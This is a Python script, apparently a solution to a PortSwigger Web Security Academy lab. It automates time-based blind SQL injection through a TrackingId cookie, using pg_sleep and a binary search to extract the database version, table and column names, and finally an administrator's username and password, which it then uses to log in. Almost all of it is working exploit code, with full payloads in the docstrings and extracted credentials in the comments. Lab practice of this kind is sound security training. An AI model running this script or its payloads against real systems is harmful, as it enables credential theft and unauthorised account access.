# python sql_injection_solution_15.py -t https://0a7a0005038fb4f982e324c5002e0007.web-security-academy.net/ --proxy http://127.0.0.1:8080

import re
import urllib.parse
import argparse
import time
# pip install httpx[http2]
import httpx   # Thay vì requests

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=True # Tự động follow redirect
        )
        
        self.original_tracking_id = ''
        self.original_session = ''
        self.domain = ''
        self.string_data = []

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """Extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def fetch_url(self):
        url = self.url + "/"
        self.session.get(url)

        # httpx: cookies là httpx.Cookies
        self.original_tracking_id = self.session.cookies.get('TrackingId')
        self.original_session = self.session.cookies.get('session')
        
        # httpx không có list_domains() → dùng domain từ URL
        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        
        print(f"[*] Original TrackingId: {self.original_tracking_id} and session: {self.original_session}")
        print(f"[!] DEBUG domain: {self.domain}")

    def send_payload(self, query, delay=5):
        """
        Gửi payload time-based blind SQLi.
        Trả về True nếu server sleep (điều kiện đúng), False nếu server không sleep.
        """
        url = self.url + "/"

        payload = f"{self.original_tracking_id}{query}"
        print(f"[!] DEBUG: {payload}")
        
        # URL-encode
        payload_encode_url = urllib.parse.quote(payload, safe='')
        
        # Set cookie trong httpx
        self.session.cookies.set('TrackingId', payload_encode_url, domain=self.domain)
        self.session.cookies.set('session', self.original_session, domain=self.domain)

        start = time.time()
        res = self.session.get(url)
        print(f"[!] DEBUG HTTP version: {res.http_version}")
        elapsed = time.time() - start

        print(f"[!] DEBUG elapsed: {elapsed:.2f}s")

        threshold = delay * 0.8
        return elapsed >= threshold

    def find_string_length_data(self, query, delay=3):
        length = 1
        while True:
            result_time_base = self.send_payload(
                query=f"'; SELECT CASE WHEN ({query} >= {length}) THEN pg_sleep({delay}) ELSE pg_sleep(0) END --",
                delay=delay
            ) 
            if result_time_base == True:
                length += 1
                print(f"[*] Length = {length}")
            else:
                actual_length = length - 1
                print(f"[*] Actual length = {actual_length}")
                return actual_length

    def extract_string_data(self, string_length, query, delay=3):
        self.string_data = []

        for i in range(1, string_length + 1):
            low, high = 32, 126 # printable ASCII range

            while low <= high:
                mid = (low + high) // 2

                payload = f"'; SELECT CASE WHEN (ASCII(SUBSTRING({query}, {i}, 1 )) > '{mid}') THEN pg_sleep({delay}) ELSE pg_sleep(0) END --"

                result_time_base = self.send_payload(
                    query=payload,
                    delay=delay
                )

                if result_time_base == True:
                    low = mid + 1   # ký tự > mid
                else:
                    high = mid - 1  # ký tự <= mid

            self.string_data.append(chr(low))
            print(f"[+] Position {i}: {chr(low)} -> {''.join(self.string_data)}")
        return ''.join(self.string_data)

    def login(self, username, password):
        # Clear cookies
        self.session.cookies.clear()
        
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        # httpx: POST với data= (giống requests)
        res_post = self.session.post(login_url, data=data)
        
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False


def main():
    parser = argparse.ArgumentParser(description="Lab: Blind SQL injection with time delays and information retrieval")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)
    exploit_bot.fetch_url()
    print(f"\n[*] Results exploit")

    """
    8METN8t9DgrVGBao'; SELECT CASE WHEN ({query} >= {length}) THEN pg_sleep({delay}) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN (LENGTH((version())) >= 1) THEN pg_sleep(3) ELSE pg_sleep(0) END --
    """
    database_version_length = exploit_bot.find_string_length_data(
        query="LENGTH((version()))",
        delay=3
    )
    print(f"[*] Database version length: {database_version_length}")
    # database_version_length = 134

    """
    8METN8t9DgrVGBao'; SELECT CASE WHEN (ASCII(SUBSTRING({query}, 1, 1 )) > '32') THEN pg_sleep({delay}) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN (ASCII(SUBSTRING((version()), 1, 1 )) > '32') THEN pg_sleep({delay}) ELSE pg_sleep(0) END --
    """
    database_version = exploit_bot.extract_string_data(
        string_length=database_version_length,
        query="version()",
        delay=2
    )
    print(f"[*] Database version: {database_version}")

    database_name_length = exploit_bot.find_string_length_data(
        query="current_database()",
        delay=2
    )
    print(f"[*] Database name length: {database_name_length}")

    # database_name_length = 12
    database_name = exploit_bot.extract_string_data(
        string_length=database_name_length,
        query="current_database()",
        delay=2
    )
    print(f"[*] Database version: {database_name}")
    # database_name = 'academy_labs'


    """
    8METN8t9DgrVGBao'; SELECT CASE WHEN ({query} >= {length}) THEN pg_sleep({delay}) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN (LENGTH((SELECT STRING_AGG(table_name, ', ') FROM information_schema.tables WHERE table_catalog = current_database() AND table_schema = 'public')) >= 1) THEN pg_sleep(3) ELSE pg_sleep(0) END --
    """
    tables_name_length = exploit_bot.find_string_length_data(
        query="LENGTH((SELECT STRING_AGG(table_name, ', ') FROM information_schema.tables WHERE table_catalog = current_database() AND table_schema = 'public'))",
        delay=2
    )
    print(f"[*] Tables name length: {tables_name_length}")
    # tables_name_length = 15

    """
    8METN8t9DgrVGBao'; SELECT CASE WHEN (ASCII(SUBSTRING({query}, {i}, 1 )) > '{mid}') THEN pg_sleep({delay}) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN (ASCII(SUBSTRING((SELECT STRING_AGG(table_name, ', ') FROM information_schema.tables WHERE table_catalog = current_database() AND table_schema = 'public'), 1, 1 )) > '32') THEN pg_sleep({delay}) ELSE pg_sleep(0) END --
    """
    tables_name = exploit_bot.extract_string_data(
        string_length=tables_name_length,
        query="(SELECT STRING_AGG(table_name, ', ') FROM information_schema.tables WHERE table_catalog = current_database() AND table_schema = 'public')",
        delay=2
    )
    print(f"[*] Tables name: {tables_name}")
    # tables_name = 'users, tracking'

    """
    8METN8t9DgrVGBao'; SELECT CASE WHEN ({query} >= {length}) THEN pg_sleep({delay}) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN (LENGTH((SELECT STRING_AGG(column_name, ', ') FROM information_schema.columns WHERE table_catalog = current_database() AND table_schema = 'public' AND table_name = 'users')) >= 1) THEN pg_sleep(3) ELSE pg_sleep(0) END --
    """
    columns_name_length = exploit_bot.find_string_length_data(
        query="LENGTH((SELECT STRING_AGG(column_name, ', ') FROM information_schema.columns WHERE table_catalog = current_database() AND table_schema = 'public' AND table_name = 'users'))",
        delay=2
    )
    print(f"[*] Columns name length: {columns_name_length}")
    # columns_name_length = 25

    """
    8METN8t9DgrVGBao'; SELECT CASE WHEN (ASCII(SUBSTRING({query}, {i}, 1 )) > '{mid}') THEN pg_sleep({delay}) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN (ASCII(SUBSTRING((SELECT STRING_AGG(column_name, ', ') FROM information_schema.columns WHERE table_catalog = current_database() AND table_schema = 'public' AND table_name = 'users'), 1, 1 )) > '32') THEN pg_sleep(2) ELSE pg_sleep(0) END --
    """
    columns_name = exploit_bot.extract_string_data(
        string_length=columns_name_length,
        query="(SELECT STRING_AGG(column_name, ', ') FROM information_schema.columns WHERE table_catalog = current_database() AND table_schema = 'public' AND table_name = 'users')",
        delay=2
    )
    print(f"[*] Columns name: {columns_name}")
    # columns_name = 'username, password, email'

    """
    8METN8t9DgrVGBao'; SELECT CASE WHEN ({query} >= {length}) THEN pg_sleep({delay}) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN ((SELECT LENGTH(username || '~' || password) FROM users LIMIT 1) >= 1) THEN pg_sleep(3) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN ((SELECT LENGTH(STRING_AGG(username || '~' || password, ', ')) FROM (SELECT username, password FROM users LIMIT 1 OFFSET 0) AS sub) >= 1) THEN pg_sleep(2) ELSE pg_sleep(0) END --
    """
    data_length = exploit_bot.find_string_length_data(
        # query="(SELECT LENGTH(username || '~' || password) FROM users LIMIT 1)",
        query="(SELECT LENGTH(STRING_AGG(username || '~' || password, ', ')) FROM (SELECT username, password FROM users LIMIT 1 OFFSET 0) AS sub)",
        delay=2
    )
    print(f"[*] Columns name length: {data_length}")
    # data_length = 34

    """
    8METN8t9DgrVGBao'; SELECT CASE WHEN (ASCII(SUBSTRING({query}, {i}, 1 )) > '{mid}') THEN pg_sleep({delay}) ELSE pg_sleep(0) END --

    8METN8t9DgrVGBao'; SELECT CASE WHEN (ASCII(SUBSTRING((SELECT STRING_AGG(username || '~' || password, ', ') FROM (SELECT username, password FROM users LIMIT 1 OFFSET 0) AS sub), 1, 1 )) > '32') THEN pg_sleep(2) ELSE pg_sleep(0) END --
    """
    data = exploit_bot.extract_string_data(
        string_length=data_length,
        query="(SELECT STRING_AGG(username || '~' || password, ', ') FROM (SELECT username, password FROM users LIMIT 1 OFFSET 0) AS sub)",
        delay=2
    )
    print(f"[*] Data: {data}")
    # data = 'administrator~9y4qqcg01mudkd3girb5'

    username = data.split('~')[0]
    password = data.split('~')[1]

    exploit_bot.login(username=username, password=password)


if __name__ == "__main__":
    main()